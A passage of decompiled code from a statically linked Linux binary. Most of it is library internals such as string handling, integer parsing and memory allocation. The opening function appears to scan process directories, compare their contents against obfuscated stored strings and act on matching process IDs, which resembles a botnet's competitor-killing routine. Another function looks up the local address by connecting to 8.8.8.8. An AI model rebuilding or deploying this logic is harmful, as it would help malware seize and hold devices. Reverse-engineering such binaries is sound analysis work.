            }
            else {
              if (iVar7 == 7) break;
              bVar2 = false;
            }
          }
        }
      } while (!bVar3);
      lVar12 = (long)iVar8;
      do {
        lVar15 = lVar12;
        lVar12 = lVar15 + 1;
      } while ((local_2239[lVar15] & 0xdf) != 0);
      pbVar14 = local_2239 + iVar8;
      local_2239[(int)lVar15] = 0;
      iVar7 = FUN_004061f2(pbVar14);
    } while (0xf < iVar7);
    FUN_0040620f(&local_2259,pbVar14);
LAB_00405f23:
    FUN_00409db0(iVar5);
    iVar5 = FUN_004061f2(&local_2259);
    if (iVar5 != 0) {
      iVar5 = 0;
      uVar9 = FUN_00405d15(0xc,0);
      lVar12 = FUN_00406570(uVar9);
      if (lVar12 != 0) {
        while ((lVar15 = FUN_004065b0(lVar12), lVar15 != 0 && (iVar5 == 0))) {
          if ((byte)(*(char *)(lVar15 + 0x13) - 0x30U) < 10) {
            lVar15 = lVar15 + 0x13;
            uVar9 = FUN_00405d15(0xc,0);
            FUN_0040620f(local_2038,uVar9);
            iVar7 = FUN_004061f2(local_2038);
            FUN_0040620f((long)iVar7 + (long)local_2038,lVar15);
            uVar9 = FUN_00405d15(0xd,0);
            iVar7 = FUN_004061f2(local_2038);
            FUN_0040620f((long)iVar7 + (long)local_2038,uVar9);
            lVar10 = FUN_00409e50(local_2038,local_1038,0x1000);
            if (lVar10 != -1) {
              uVar9 = FUN_00405d15(0xc,0);
              FUN_0040620f(local_2038,uVar9);
              iVar7 = FUN_004061f2(local_2038);
              FUN_0040620f((long)iVar7 + (long)local_2038,lVar15);
              FUN_00405d15(0xe,0);
              iVar7 = FUN_004061f2(local_2038);
              FUN_0040620f((long)iVar7 + (long)local_2038);
              lVar10 = FUN_00406570(local_2038);
              if (lVar10 != 0) {
                while ((lVar11 = FUN_004065b0(lVar10), lVar11 != 0 && (iVar5 == 0))) {
                  FUN_00406242(local_1038,0x1000);
                  uVar9 = FUN_00405d15(0xc,0);
                  FUN_0040620f(local_2038,uVar9);
                  iVar7 = FUN_004061f2(local_2038);
                  FUN_0040620f((long)iVar7 + (long)local_2038,lVar15);
                  uVar9 = FUN_00405d15(0xe,0);
                  iVar7 = FUN_004061f2(local_2038);
                  FUN_0040620f((long)iVar7 + (long)local_2038,uVar9);
                  iVar7 = FUN_004061f2(local_2038);
                  FUN_0040620f((long)iVar7 + (long)local_2038,&DAT_0040c1ec);
                  iVar7 = FUN_004061f2(local_2038);
                  FUN_0040620f((long)iVar7 + (long)local_2038,lVar11 + 0x13);
                  lVar11 = FUN_00409e50(local_2038,local_1038,0x1000);
                  if (lVar11 != -1) {
                    uVar6 = FUN_004061f2(local_1038);
                    iVar7 = FUN_004062df(local_1038,uVar6,&local_2259);
                    if (iVar7 != -1) {
                      iVar5 = 1;
                      uVar6 = FUN_00406445(lVar15,10);
                      FUN_004094c0(uVar6);
                    }
                  }
                }
                FUN_00406540(lVar10);
              }
            }
          }
        }
        FUN_00406540(lVar12);
      }
      FUN_00409ee0(1);
      FUN_00405d0c(0xc);
      FUN_00405d0c(0xd);
      FUN_00405d0c(0xe);
      return iVar5;
    }
    FUN_00405d0c(0xc);
    FUN_00405d0c(0xd);
    FUN_00405d0c(0xe);
  }
  return 0;
}

// ---- FUN_004061f2 @ 004061f2 ----

void FUN_004061f2(void)

{
  FUN_004097e0();
  return;
}

// ---- FUN_004061fa @ 004061fa ----

void FUN_004061fa(long param_1,long param_2,uint param_3)

{
  ulong uVar1;
  
  for (uVar1 = 0; uVar1 != param_3; uVar1 = uVar1 + 1) {
    *(undefined1 *)(param_1 + uVar1) = *(undefined1 *)(param_2 + uVar1);
  }
  return;
}

// ---- FUN_0040620f @ 0040620f ----

int FUN_0040620f(undefined8 param_1,undefined8 param_2)

{
  int iVar1;
  
  iVar1 = FUN_004061f2(param_2);
  FUN_004061fa(param_1,param_2,iVar1 + 1);
  return iVar1;
}

// ---- FUN_00406242 @ 00406242 ----

void FUN_00406242(long param_1,uint param_2)

{
  ulong uVar1;
  
  for (uVar1 = 0; uVar1 != param_2; uVar1 = uVar1 + 1) {
    *(undefined1 *)(param_1 + uVar1) = 0;
  }
  return;
}

// ---- FUN_00406255 @ 00406255 ----

undefined2 * FUN_00406255(uint param_1,uint param_2,undefined2 *param_3)

{
  char cVar1;
  bool bVar2;
  ulong uVar3;
  uint uVar4;
  char cVar6;
  bool bVar7;
  char local_2a [33];
  undefined1 local_9;
  ulong uVar5;
  
  if (param_3 != (undefined2 *)0x0) {
    if (param_1 == 0) {
      *param_3 = 0x30;
    }
    else {
      local_9 = 0;
      if ((param_2 == 10) && ((int)param_1 < 0)) {
        param_1 = -param_1;
        bVar2 = true;
      }
      else {
        bVar2 = false;
      }
      uVar3 = 0x20;
      do {
        uVar5 = uVar3;
        cVar1 = (char)((ulong)param_1 % (ulong)param_2);
        cVar6 = cVar1 + '7';
        if ((int)((ulong)param_1 % (ulong)param_2) < 10) {
          cVar6 = cVar1 + '0';
        }
        local_2a[uVar5] = cVar6;
        bVar7 = param_2 <= param_1;
        uVar3 = uVar5 - 1;
        param_1 = param_1 / param_2;
      } while (bVar7);
      if (bVar2) {
        uVar4 = (int)uVar5 - 1;
        uVar5 = (ulong)uVar4;
        local_2a[(int)uVar4] = '-';
      }
      FUN_0040620f(param_3,local_2a + (int)uVar5);
    }
  }
  return param_3;
}

// ---- FUN_004062df @ 004062df ----

int FUN_004062df(byte *param_1,int param_2,long param_3)

{
  int iVar1;
  byte bVar2;
  int iVar3;
  int iVar4;
  byte bVar5;
  
  iVar3 = (int)param_1;
  iVar1 = FUN_004061f2(param_3);
  iVar4 = 0;
  do {
    while( true ) {
      if ((param_2 + iVar3) - (int)param_1 < 1) {
        return -1;
      }
      bVar5 = *param_1;
      param_1 = param_1 + 1;
      bVar2 = *(byte *)(param_3 + iVar4);
      if ((byte)(bVar5 + 0xbf) < 0x1a) {
        bVar5 = bVar5 | 0x60;
      }
      if ((byte)(bVar2 + 0xbf) < 0x1a) {
        bVar2 = bVar2 | 0x60;
      }
      if (bVar5 == bVar2) break;
      iVar4 = 0;
    }
    iVar4 = iVar4 + 1;
  } while (iVar1 != iVar4);
  return (int)param_1 - iVar3;
}

// ---- FUN_00406346 @ 00406346 ----

undefined4 FUN_00406346(void)

{
  int iVar1;
  undefined4 *puVar2;
  undefined4 local_2c;
  undefined2 local_28;
  undefined2 local_26;
  undefined4 local_24;
  
  local_2c = 0x10;
  puVar2 = (undefined4 *)FUN_004069c0();
  *puVar2 = 0;
  iVar1 = FUN_00409020(2,2,0);
  local_24 = 0;
  if (iVar1 != -1) {
    local_28 = 2;
    local_24 = FUN_00408d50(0x8080808);
    local_26 = FUN_00408d60(0x35);
    FUN_00408cb0(iVar1,&local_28,0x10);
    FUN_00408cf0(iVar1,&local_28,&local_2c);
    FUN_00409db0(iVar1);
  }
  return local_24;
}

// ---- FUN_004063d0 @ 004063d0 ----

char * FUN_004063d0(char *param_1,int param_2,undefined4 param_3)

{
  char cVar1;
  int iVar2;
  int iVar3;
  char *pcVar4;
  
  iVar3 = 0;
  pcVar4 = param_1;
  while( true ) {
    iVar2 = FUN_00409e20(param_3,pcVar4,1);
    if (iVar2 != 1) {
      if (iVar3 == 0) {
        param_1 = (char *)0x0;
      }
      return param_1;
    }
    iVar3 = iVar3 + 1;
    if (param_2 <= iVar3) break;
    cVar1 = *pcVar4;
    pcVar4 = pcVar4 + 1;
    if (cVar1 == '\n') {
      return param_1;
    }
  }
  return param_1;
}

// ---- FUN_00406420 @ 00406420 ----

bool FUN_00406420(byte param_1)

{
  return (byte)((param_1 & 0xdf) + 0xbf) < 0x1a;
}

// ---- FUN_00406430 @ 00406430 ----

bool FUN_00406430(char param_1)

{
  return (byte)(param_1 - 9U) < 2 || param_1 == ' ';
}

// ---- FUN_00406445 @ 00406445 ----

ulong FUN_00406445(char *param_1,uint param_2)

{
  int iVar1;
  int iVar2;
  ulong uVar3;
  ulong uVar4;
  int iVar5;
  ulong uVar6;
  ulong extraout_RDX;
  ulong uVar7;
  char *pcVar8;
  ulong uVar9;
  int iVar10;
  ulong uVar11;
  
  uVar11 = (ulong)param_2;
  do {
    pcVar8 = param_1;
    uVar6 = (ulong)(uint)(int)*pcVar8;
    param_1 = pcVar8 + 1;
    iVar1 = FUN_00406430((int)*pcVar8);
  } while (iVar1 != 0);
  if ((int)uVar6 == 0x2d) {
    uVar6 = (ulong)(uint)(int)*param_1;
    param_1 = pcVar8 + 2;
    uVar3 = 0x8000000000000000;
    iVar1 = 1;
  }
  else {
    uVar3 = 0x7fffffffffffffff;
    iVar1 = 0;
    if ((int)uVar6 == 0x2b) {
      uVar6 = (ulong)(uint)(int)*param_1;
      param_1 = pcVar8 + 2;
      iVar1 = 0;
    }
  }
  uVar7 = (ulong)(int)uVar11;
  uVar9 = 0;
  uVar4 = uVar3 / uVar7;
  uVar3 = uVar3 % uVar7;
  iVar10 = 0;
  do {
    iVar5 = (int)uVar6;
    if ((byte)((char)uVar6 - 0x30U) < 10) {
      iVar5 = iVar5 + -0x30;
      pcVar8 = param_1;
    }
    else {
      iVar2 = FUN_00406420(uVar6 & 0xffffffff);
      if (iVar2 == 0) {
LAB_00406516:
        if (iVar10 == -1) {
          uVar9 = (long)iVar1 + 0x7fffffffffffffff;
        }
        else if (iVar1 != 0) {
          uVar9 = -uVar9;
        }
        return uVar9 & 0xffffffff;
      }
      iVar2 = 0x57;
      if ((byte)((char)uVar6 + 0xbfU) < 0x1a) {
        iVar2 = 0x37;
      }
      iVar5 = iVar5 - iVar2;
      uVar3 = extraout_RDX;
      pcVar8 = param_1;
    }
    if ((int)uVar11 <= iVar5) goto LAB_00406516;
    if ((iVar10 == -1) || (uVar4 < uVar9)) {
      iVar10 = -1;
    }
    else if ((uVar9 != uVar4) || (iVar10 = -1, iVar5 <= (int)uVar3)) {
      iVar10 = 1;
      uVar9 = uVar9 * uVar7 + (long)iVar5;
    }
    param_1 = pcVar8 + 1;
    uVar6 = (ulong)(uint)(int)*pcVar8;
  } while( true );
}

// ---- FUN_00406540 @ 00406540 ----

undefined4 FUN_00406540(long param_1)

{
  undefined4 uVar1;
  
  uVar1 = FUN_00409db0(*(undefined4 *)(param_1 + 8));
  thunk_FUN_004073b0(param_1);
  return uVar1;
}

// ---- FUN_00406570 @ 00406570 ----

long FUN_00406570(undefined8 param_1)

{
  int iVar1;
  long lVar2;
  
  iVar1 = FUN_00406be0(param_1,0x90000);
  if (-1 < iVar1) {
    lVar2 = FUN_00406d80(1,0x818);
    if (lVar2 != 0) {
      *(int *)(lVar2 + 8) = iVar1;
      return lVar2;
    }
    syscall();
  }
  return 0;
}

// ---- FUN_004065b0 @ 004065b0 ----
long FUN_004065b0(undefined8 *param_1)

{
  long lVar1;
  int iVar2;
  
  iVar2 = *(int *)((long)param_1 + 0xc);
  if (iVar2 < *(int *)(param_1 + 2)) {
    lVar1 = (long)iVar2;
  }
  else {
    syscall();
    *(undefined4 *)(param_1 + 2) = 0xd9;
    iVar2 = 0;
    lVar1 = 0;
    *(undefined4 *)((long)param_1 + 0xc) = 0;
  }
  lVar1 = (long)param_1 + lVar1 + 0x18;
  *(uint *)((long)param_1 + 0xc) = iVar2 + (uint)*(ushort *)(lVar1 + 0x10);
  *param_1 = *(undefined8 *)(lVar1 + 8);
  return lVar1;
}

// ---- FUN_00406640 @ 00406640 ----
void FUN_00406640(long *param_1,char *param_2)

{
  char cVar1;
  long lVar2;
  ulong *puVar3;
  char *pcVar4;
  long lVar5;
  ulong uVar6;
  byte *pbVar7;
  byte local_158 [6];
  byte abStack_152 [26];
  ulong local_138 [31];
  char *local_40;
  long local_38;
  
  pbVar7 = local_158;
  puVar3 = local_138;
  for (lVar5 = 0x26; lVar5 != 0; lVar5 = lVar5 + -1) {
    *puVar3 = 0;
    puVar3 = puVar3 + 1;
  }
  if (*param_1 == 0) {
    lVar5 = 8;
  }
  else {
    lVar5 = 0;
    do {
      lVar2 = lVar5;
      lVar5 = lVar2 + 1;
    } while (param_1[lVar5] != 0);
    lVar5 = lVar2 * 8 + 0x10;
  }
  DAT_0040e108 = (ulong *)(lVar5 + (long)param_1);
  uVar6 = *DAT_0040e108;
  puVar3 = DAT_0040e108 + 1;
  if (uVar6 == 0) {
    _DAT_0040e0e8 = 0;
    local_138[6] = 0;
  }
  else {
    do {
      if (uVar6 < 0x26) {
        local_138[uVar6] = *puVar3;
      }
      uVar6 = puVar3[1];
      puVar3 = puVar3 + 2;
    } while (uVar6 != 0);
    _DAT_0040e0e8 = local_138[0x10];
    if (local_38 != 0) {
      DAT_0040e0d0 = local_38;
    }
  }
  if ((param_2 == (char *)0x0) && (param_2 = local_40, local_40 == (char *)0x0)) {
    DAT_0040e0d8 = "";
    DAT_0040e0e0 = "";
  }
  else {
    cVar1 = *param_2;
    pcVar4 = param_2;
    DAT_0040e0e0 = param_2;
    while (DAT_0040e0d8 = param_2, cVar1 != '\0') {
      pcVar4 = pcVar4 + 1;
      if (cVar1 == '/') {
        DAT_0040e0e0 = pcVar4;
      }
      cVar1 = *pcVar4;
    }
  }
  _DAT_0040e130 = local_138[6];
  DAT_0040e578 = param_1;
  FUN_0040a010(local_138);
  FUN_00406950(local_138[0x19]);
  if (((local_138[0xb] != local_138[0xc]) || (local_138[0xd] != local_138[0xe])) ||
     (local_138[0x17] != 0)) {
    abStack_152[10] = 2;
    abStack_152[0xb] = 0;
    abStack_152[0xc] = 0;
    abStack_152[0xd] = 0;
    abStack_152[0xe] = 0;
    abStack_152[0xf] = 0;
    abStack_152[0x10] = 0;
    abStack_152[0x11] = 0;
    syscall();
    do {
      if ((pbVar7[6] & 0x20) != 0) {
        syscall();
      }
      pbVar7 = pbVar7 + 8;
    } while (pbVar7 != abStack_152 + 0x12);
    DAT_0040e102 = 1;
  }
  return;
}

// ---- FUN_00406880 @ 00406880 ----

void FUN_00406880(void)

{
  undefined **ppuVar1;
  
  FUN_00401000();
  ppuVar1 = &PTR_thunk_FUN_004016e0_0040df50;
  do {
    (*(code *)*ppuVar1)();
    ppuVar1 = ppuVar1 + 1;
  } while (ppuVar1 < &PTR_FUN_0040df58);
  return;
}

// ---- FUN_00406910 @ 00406910 ----

void FUN_00406910(code *param_1,undefined8 *param_2,undefined8 *param_3)

{
  undefined8 uVar1;
  undefined8 uVar2;
  undefined8 uVar3;
  uint uVar4;
  undefined8 *extraout_RDX;
  undefined8 *puVar5;
  long unaff_RBX;
  undefined8 *unaff_RBP;
  ulong uVar6;
  code *pcVar7;
  code *unaff_R12;
  undefined8 *unaff_R13;
  
  do {
    pcVar7 = param_1;
    puVar5 = param_3;
    *(code **)((long)register0x00000020 + -8) = unaff_R12;
    *(undefined8 **)((long)register0x00000020 + -0x10) = unaff_RBP;
    *(long *)((long)register0x00000020 + -0x18) = unaff_RBX;
    uVar1 = *puVar5;
    *(undefined8 *)((long)register0x00000020 + -0x20) = 0x406931;
    FUN_00406640(puVar5 + (long)(int)param_2 + 1,uVar1);
    uVar6 = (ulong)param_2 & 0xffffffff;
    uVar1 = *(undefined8 *)((long)register0x00000020 + -0x18);
    uVar2 = *(undefined8 *)((long)register0x00000020 + -0x10);
    uVar3 = *(undefined8 *)((long)register0x00000020 + -8);
    *(undefined8 **)((long)register0x00000020 + -8) = unaff_R13;
    unaff_RBX = (long)(int)param_2;
    *(undefined8 *)((long)register0x00000020 + -0x10) = uVar3;
    unaff_R13 = puVar5 + unaff_RBX + 1;
    *(undefined8 *)((long)register0x00000020 + -0x18) = uVar2;
    *(undefined8 *)((long)register0x00000020 + -0x20) = uVar1;
    *(undefined8 *)((long)register0x00000020 + -0x30) = 0x4068f4;
    FUN_00406880();
    *(undefined8 *)((long)register0x00000020 + -0x30) = 0x4068ff;
    param_2 = puVar5;
    uVar4 = (*pcVar7)(uVar6,puVar5,unaff_R13);
    param_1 = (code *)(ulong)uVar4;
    *(undefined8 *)((long)register0x00000020 + -0x30) = 0x406906;
    FUN_00401040();
    param_3 = extraout_RDX;
    register0x00000020 = (BADSPACEBASE *)((long)register0x00000020 + -0x28);
    unaff_RBP = puVar5;
    unaff_R12 = pcVar7;
  } while( true );
}

// ---- FUN_00406950 @ 00406950 ----

void FUN_00406950(long param_1)

{
  long *in_FS_OFFSET;
  
  if (param_1 == 0) {
    DAT_0040e0c8 = 0x10ab5482cca528;
  }
  else {
    FUN_0040986d(&DAT_0040e0c8,param_1,8);
  }
  DAT_0040e0c8._0_2_ = (ushort)(byte)DAT_0040e0c8;
  *(undefined8 *)(*in_FS_OFFSET + 0x28) = DAT_0040e0c8;
  return;
}

// ---- FUN_004069b0 @ 004069b0 ----

void FUN_004069b0(void)

{
  do {
  } while( true );
}

// ---- FUN_004069c0 @ 004069c0 ----

long FUN_004069c0(void)

{
  long *in_FS_OFFSET;
  
  return *in_FS_OFFSET + 0x34;
}

// ---- FUN_004069e0 @ 004069e0 ----

void FUN_004069e0(void)

{
  return;
}

// ---- FUN_004069f0 @ 004069f0 ----

void FUN_004069f0(void)

{
  undefined **ppuVar1;
  
  ppuVar1 = &PTR_DAT_0040df60;
  do {
    ppuVar1 = ppuVar1 + -1;
    (*(code *)*ppuVar1)();
  } while (&PTR_FUN_0040df58 < ppuVar1);
  FUN_0040bcd0();
  return;
}

// ---- FUN_00406a30 @ 00406a30 ----
undefined8 FUN_00406a30(int param_1,int param_2,ulong param_3)

{
  undefined8 uVar1;
  long lVar2;
  long in_FS_OFFSET;
  undefined1 local_60 [8];
  undefined4 local_58;
  undefined1 *local_50;
  undefined1 *local_48;
  long local_40;
  undefined1 local_38 [16];
  ulong local_28;
  
  local_50 = &stack0x00000008;
  local_40 = *(long *)(in_FS_OFFSET + 0x28);
  local_48 = local_38;
  local_58 = 0x10;
  local_28 = param_3;
  if (param_2 == 4) {
    param_3 = param_3 | 0x8000;
    lVar2 = 4;
LAB_00406b04:
    syscall();
  }
  else {
    if (param_2 == 7) {
      uVar1 = thunk_FUN_00409aa0(0x48,(long)param_1,7,param_3,0,0,0);
      uVar1 = FUN_00406ca0(uVar1);
      goto LAB_00406b16;
    }
    if (param_2 == 9) {
      syscall();
      uVar1 = FUN_00406ca0(0x48,0x10,local_60);
      goto LAB_00406b16;
    }
    if (param_2 != 0x406) {
      lVar2 = (long)param_2;
      goto LAB_00406b04;
    }
    syscall();
    lVar2 = 2;
    param_3 = 1;
    syscall();
  }
  uVar1 = FUN_00406ca0(0x48,lVar2,param_3);
LAB_00406b16:
  if (local_40 == *(long *)(in_FS_OFFSET + 0x28)) {
    return uVar1;
  }
  FUN_004069b0();
}

// ---- FUN_00406be0 @ 00406be0 ----

void FUN_00406be0(undefined8 param_1,uint param_2,undefined4 param_3)

{
  long lVar1;
  int iVar2;
  undefined4 uVar3;
  long in_FS_OFFSET;
  
  lVar1 = *(long *)(in_FS_OFFSET + 0x28);
  if (((param_2 & 0x40) != 0) || (uVar3 = 0, (~param_2 & 0x410000) == 0)) {
    uVar3 = param_3;
  }
  iVar2 = thunk_FUN_00409aa0(2,param_1,(long)(int)(param_2 | 0x8000),uVar3,0,0);
  if ((-1 < iVar2) && ((param_2 & 0x80000) != 0)) {
    syscall();
  }
  FUN_00406ca0((long)iVar2);
  if (lVar1 == *(long *)(in_FS_OFFSET + 0x28)) {
    return;
  }
  FUN_004069b0();
}

// ---- FUN_00406ca0 @ 00406ca0 ----

ulong FUN_00406ca0(ulong param_1)

{
  int *piVar1;
  
  if (param_1 < 0xfffffffffffff001) {
    return param_1;
  }
  piVar1 = (int *)FUN_004069c0();
  *piVar1 = -(int)param_1;
  return 0xffffffffffffffff;
}

// ---- FUN_00406ce0 @ 00406ce0 ----

void FUN_00406ce0(void)

{
  long lVar1;
  long in_FS_OFFSET;
  
  lVar1 = *(long *)(in_FS_OFFSET + 0x28);
  syscall();
  FUN_00406ca0(0x9d);
  if (lVar1 == *(long *)(in_FS_OFFSET + 0x28)) {
    return;
  }
  FUN_004069b0();
}

// ---- FUN_00406d80 @ 00406d80 ----

long FUN_00406d80(ulong param_1,ulong param_2)

{
  undefined1 auVar1 [16];
  undefined1 auVar2 [16];
  int iVar3;
  long lVar4;
  long lVar5;
  undefined4 *puVar6;
  ulong uVar7;
  long lVar8;
  
  if ((param_2 == 0) ||
     (auVar1._8_8_ = 0, auVar1._0_8_ = param_2, auVar2._8_8_ = 0, auVar2._0_8_ = param_1,
     SUB168(auVar1 * auVar2,8) == 0)) {
    param_2 = param_2 * param_1;
    lVar4 = thunk_FUN_004083d0(param_2);
    if (lVar4 != 0) {
      if ((DAT_0040e524 == 0) && (iVar3 = FUN_004088a0(lVar4), iVar3 != 0)) {
        return lVar4;
      }
      if (0xfff < param_2) {
        lVar8 = lVar4 + param_2;
        uVar7 = (ulong)((uint)lVar8 & 0xfff);
LAB_00406df0:
        lVar5 = FUN_0040989f(lVar8 - uVar7,0);
        param_2 = lVar5 - lVar4;
        if (0xfff < param_2) {
          lVar8 = lVar5;
          do {
            if (*(long *)(lVar8 + -0x10) != 0 || *(long *)(lVar8 + -8) != 0) {
              uVar7 = (0x1000 - lVar5) + lVar8;
              break;
            }
            lVar8 = lVar8 + -0x10;
            uVar7 = 0;
          } while (lVar8 != lVar5 + -0x1000);
          goto LAB_00406df0;
        }
      }
      lVar4 = FUN_0040989f(lVar4,0,param_2);
      return lVar4;
    }
  }
  else {
    puVar6 = (undefined4 *)FUN_004069c0();
    *puVar6 = 0xc;
  }
  return 0;
}

// ---- thunk_FUN_004073b0 @ 00406ea0 ----

void thunk_FUN_004073b0(void)

{
  FUN_004073b0();
  return;
}

// ---- thunk_FUN_004083d0 @ 00406eb0 ----

void thunk_FUN_004083d0(void)

{
  FUN_004083d0();
  return;
}

// ---- FUN_00406ec0 @ 00406ec0 ----

void FUN_00406ec0(ulong param_1)

{
  ulong uVar1;
  uint uVar2;
  uint uVar3;
  long lVar4;
  uint uVar5;
  
  if ((param_1 & 0xf) != 0) {
    do {
    } while( true );
  }
  uVar3 = (uint)*(ushort *)(param_1 - 2);
  uVar2 = *(byte *)(param_1 - 3) & 0x1f;
  uVar5 = *(byte *)(param_1 - 3) & 0x1f;
  if (*(char *)(param_1 - 4) != '\0') {
    if (*(ushort *)(param_1 - 2) != 0) {
      do {
      } while( true );
    }
    uVar3 = *(uint *)(param_1 - 8);
    if ((int)uVar3 < 0x10000) {
      do {
      } while( true );
    }
  }
  lVar4 = param_1 - (long)(int)(uVar3 << 4);
  uVar1 = *(ulong *)(lVar4 + -0x10);
  if (*(long *)(uVar1 + 0x10) != lVar4 + -0x10) {
    do {
    } while( true );
  }
  if ((*(byte *)(uVar1 + 0x20) & 0x1f) < uVar2) {
    do {
    } while( true );
  }
  if ((*(uint *)(uVar1 + 0x18) >> uVar5 & 1) != 0) {
    do {
    } while( true );
  }
  if ((*(uint *)(uVar1 + 0x1c) >> uVar5 & 1) != 0) {
    do {
    } while( true );
  }
  if (*(long *)(uVar1 & 0xfffffffffffff000) != DAT_0040e180) {
    do {
    } while( true );
  }
  uVar5 = *(ushort *)(uVar1 + 0x20) >> 6 & 0x3f;
  if ((byte)uVar5 < 0x30) {
    if ((int)uVar3 < (int)(*(ushort *)(&DAT_0040c280 + (ulong)uVar5 * 2) * uVar2)) {
      do {
      } while( true );
    }
    if ((int)((uVar2 + 1) * (uint)*(ushort *)(&DAT_0040c280 + (ulong)uVar5 * 2)) <= (int)uVar3) {
LAB_00406fb9:
      do {
      } while( true );
    }
  }
  else if ((~*(ushort *)(uVar1 + 0x20) & 0xfc0) != 0) goto LAB_00406fb9;
  if ((0xfff < *(ulong *)(uVar1 + 0x20)) &&
     (((*(ulong *)(uVar1 + 0x20) & 0xfffffffffffff000) >> 4) - 1 < (ulong)(long)(int)uVar3)) {
    do {
    } while( true );
  }
  return;
}

// ---- FUN_00406fd0 @ 00406fd0 ----
undefined8 FUN_00406fd0(undefined1 (*param_1) [16],byte param_2)

{
  byte bVar1;
  long *plVar2;
  undefined1 (*pauVar3) [16];
  ulong uVar4;
  uint uVar5;
  undefined8 uVar6;
  undefined1 (*pauVar7) [16];
  char cVar8;
  long lVar9;
  uint uVar10;
  uint uVar11;
  int iVar12;
  uint uVar13;
  
  uVar10 = 1 << (param_2 & 0x1f);
  bVar1 = param_1[2][0];
  uVar11 = *(uint *)(param_1[1] + 0xc) | *(uint *)(param_1[1] + 8);
  uVar5 = *(ushort *)param_1[2] >> 6 & 0x3f;
  uVar13 = bVar1 & 0x1f;
  if ((uVar10 + uVar11 != (2 << (bVar1 & 0x1f)) + -1) || ((bVar1 & 0x20) == 0)) {
    if (uVar11 == 0) {
      if (0x2f < uVar5) {
        do {
        } while( true );
      }
      if (*(undefined1 (**) [16])(&DAT_0040e1d0 + (long)(int)uVar5 * 8) == param_1)
      goto LAB_00407080;
      if (*(long *)(*param_1 + 8) == 0) {
        if (*(long *)*param_1 != 0) {
          do {
          } while( true );
        }
        lVar9 = (long)(int)uVar5 + 10;
        plVar2 = (long *)(&DAT_0040e180)[lVar9];
        if (plVar2 == (long *)0x0) {
          *(undefined1 (**) [16])*param_1 = param_1;
          *(undefined1 (**) [16])(*param_1 + 8) = param_1;
          (&DAT_0040e180)[lVar9] = param_1;
        }
        else {
          *(long **)(*param_1 + 8) = plVar2;
          lVar9 = *plVar2;
          *(long *)*param_1 = lVar9;
          *(undefined1 (**) [16])(lVar9 + 8) = param_1;
          **(undefined8 **)(*param_1 + 8) = param_1;
        }
        goto LAB_00407080;
      }
      goto LAB_00407044;
    }
    goto LAB_00407080;
  }
  pauVar3 = *(undefined1 (**) [16])(*param_1 + 8);
  if (0x2f < uVar5) {
    if (pauVar3 != (undefined1 (*) [16])0x0) {
      do {
      } while( true );
    }
    goto LAB_004071a2;
  }
  uVar4 = *(ulong *)param_1[2];
  if ((bVar1 & 0x1f) == 0) {
    if ((0xfff < uVar4) &&
       ((ulong)(long)(int)((uint)*(ushort *)(&DAT_0040c280 + (long)(int)uVar5 * 2) << 4) <=
        (uVar4 & 0xfffffffffffff000) - 0x10)) goto LAB_00407120;
joined_r0x00407246:
    if (pauVar3 == (undefined1 (*) [16])0x0) {
      lVar9 = (long)(int)uVar5;
      goto LAB_004070ea;
    }
    pauVar7 = *(undefined1 (**) [16])(&DAT_0040e1d0 + (long)(int)uVar5 * 8);
    if (param_1 != pauVar3) goto LAB_00407162;
LAB_00407385:
    *(undefined8 *)(&DAT_0040e1d0 + (long)(int)uVar5 * 8) = 0;
LAB_0040717e:
    *param_1 = (undefined1  [16])0x0;
    if ((param_1 == pauVar7) &&
       (lVar9 = *(long *)(&DAT_0040e1d0 + (long)(int)uVar5 * 8), lVar9 != 0)) {
      if (*(int *)(lVar9 + 0x18) != 0) {
        do {
        } while( true );
      }
      iVar12 = 2 << (*(byte *)(*(long *)(lVar9 + 0x10) + 8) & 0x1f);
      do {
        uVar10 = *(uint *)(lVar9 + 0x1c);
        LOCK();
        uVar5 = *(uint *)(lVar9 + 0x1c);
        if (uVar10 == uVar5) {
          *(uint *)(lVar9 + 0x1c) = -iVar12 & uVar10;
          uVar5 = uVar10;
        }
        UNLOCK();
      } while (uVar10 != uVar5);
      *(uint *)(lVar9 + 0x18) = iVar12 - 1U & uVar10;
    }
    uVar5 = *(ushort *)param_1[2] >> 6 & 0x3f;
    if (0x2f < uVar5) goto LAB_004071a2;
    lVar9 = (long)(int)uVar5;
    uVar13 = (byte)param_1[2][0] & 0x1f;
  }
  else {
    if (uVar4 < 0x1000) goto joined_r0x00407246;
LAB_00407120:
    lVar9 = (long)(int)uVar5;
    if (param_1 == pauVar3) {
      if (((uVar5 - 7 < 0x20) && (99 < (byte)(&DAT_0040e4f0)[(int)(uVar5 - 7)])) &&
         ((*(ulong *)(&DAT_0040e350 + lVar9 * 8) < (ulong)((long)(int)(uVar13 + 1) * 9) ||
          (0x13 < uVar13 + 1)))) {
        if ((uVar11 == 0) && (*(undefined1 (**) [16])(&DAT_0040e1d0 + lVar9 * 8) != pauVar3)) {
LAB_00407044:
          do {
          } while( true );
        }
LAB_00407080:
        LOCK();
        *(uint *)(param_1[1] + 0xc) = *(uint *)(param_1[1] + 0xc) | uVar10;
        UNLOCK();
        return 0;
      }
      pauVar7 = *(undefined1 (**) [16])(&DAT_0040e1d0 + lVar9 * 8);
      goto LAB_00407385;
    }
    if (pauVar3 != (undefined1 (*) [16])0x0) {
      pauVar7 = *(undefined1 (**) [16])(&DAT_0040e1d0 + lVar9 * 8);
LAB_00407162:
      *(undefined1 (**) [16])(*(long *)*param_1 + 8) = pauVar3;
      *(undefined8 *)*pauVar3 = *(undefined8 *)*param_1;
      if (param_1 == *(undefined1 (**) [16])(&DAT_0040e1d0 + (long)(int)uVar5 * 8)) {
        (&DAT_0040e180)[(long)(int)uVar5 + 10] = *(undefined8 *)(*param_1 + 8);
      }
      goto LAB_0040717e;
    }
  }
LAB_004070ea:
  *(long *)(&DAT_0040e350 + lVar9 * 8) =
       *(long *)(&DAT_0040e350 + lVar9 * 8) - (long)(int)(uVar13 + 1);
LAB_004071a2:
  if (*(ulong *)param_1[2] < 0x1000) {
    lVar9 = *(long *)param_1[1];
    uVar6 = FUN_00406ec0(lVar9);
    bVar1 = *(byte *)(lVar9 + -3);
    **(undefined8 **)param_1[1] = 0;
    uVar6 = FUN_00406fd0(uVar6,bVar1 & 0x1f);
  }
  else {
    cVar8 = DAT_0040e510 + '\x01';
    if (DAT_0040e510 == -1) {
      cVar8 = '\x01';
      _DAT_0040e4d0 = (undefined1  [16])0x0;
      _DAT_0040e4e0 = (undefined1  [16])0x0;
    }
    DAT_0040e510 = cVar8;
    if (uVar5 - 7 < 0x20) {
      (&DAT_0040e4d0)[(int)(uVar5 - 7)] = cVar8;
    }
    uVar6 = *(undefined8 *)param_1[1];
  }
